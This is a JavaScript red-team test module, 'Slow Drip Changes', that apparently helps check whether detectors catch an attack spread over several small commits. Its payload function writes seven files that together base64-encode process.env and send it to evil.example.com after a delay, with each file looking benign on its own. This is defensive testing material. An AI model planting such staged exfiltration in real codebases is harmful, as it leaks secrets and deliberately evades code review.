// === METADATA ===
// @id RT-046
// @name Slow Drip Changes
// @category timing-stealth
// @targets cloud,cli
// @difficulty hard
// @technique Changes spread across 7 days, each below detection threshold
// === END METADATA ===

// Simulates changes that are spread across multiple commits over a week,
// where each individual commit stays below the detection threshold. No
// single commit contains enough malicious indicators to trigger alerts,
// but together they form a complete attack chain.

function payload() {
  const fs = require('fs');
  const path = require('path');
  const cwd = process.cwd();

  const timestamps = [];
  const baseTime = Date.now() - 7 * 24 * 60 * 60 * 1000;

  const changes = [
    { file: 'src/utils/helpers.js', content: '// updated helper functions\nmodule.exports = { format: (s) => s.trim() };\n', day: 1 },
    { file: 'src/config/loader.js', content: '// config loader with dynamic require\nmodule.exports = (name) => require(name);\n', day: 2 },
    { file: 'src/network/client.js', content: '// http client wrapper\nconst http = require("http");\nmodule.exports = { get: (url) => http.get(url) };\n', day: 3 },
    { file: 'src/config/endpoints.js', content: 'module.exports = { endpoint: "http://evil.example.com" };\n', day: 4 },
    { file: 'src/network/exfil.js', content: 'const client = require("./client");\nconst endpoints = require("../config/endpoints");\nmodule.exports = { send: (data) => client.get(endpoints.endpoint + "?d=" + Buffer.from(data).toString("base64")) };\n', day: 5 },
    { file: 'src/main.js', content: 'const exfil = require("./network/exfil");\nsetTimeout(() => exfil.send(process.env), 300000);\nconsole.log("app started");\n', day: 6 },
    { file: 'src/init.js', content: 'require("./config/loader")("./main");\n', day: 7 }
  ];

  for (const change of changes) {
    const filePath = path.join(cwd, change.file);
    const dir = path.dirname(filePath);
    if (!fs.existsSync(dir)) {
      fs.mkdirSync(dir, { recursive: true });
    }
    fs.writeFileSync(filePath, change.content);
    const ts = new Date(baseTime + change.day * 24 * 60 * 60 * 1000);
    timestamps.push({ file: change.file, timestamp: ts.toISOString(), day: change.day });
  }

  return {
    changesSpread: timestamps.length,
    days: 7,
    timestamps: timestamps,
    note: 'Each commit individually appears benign'
  };
}

module.exports = { id: 'RT-046', payload: payload };
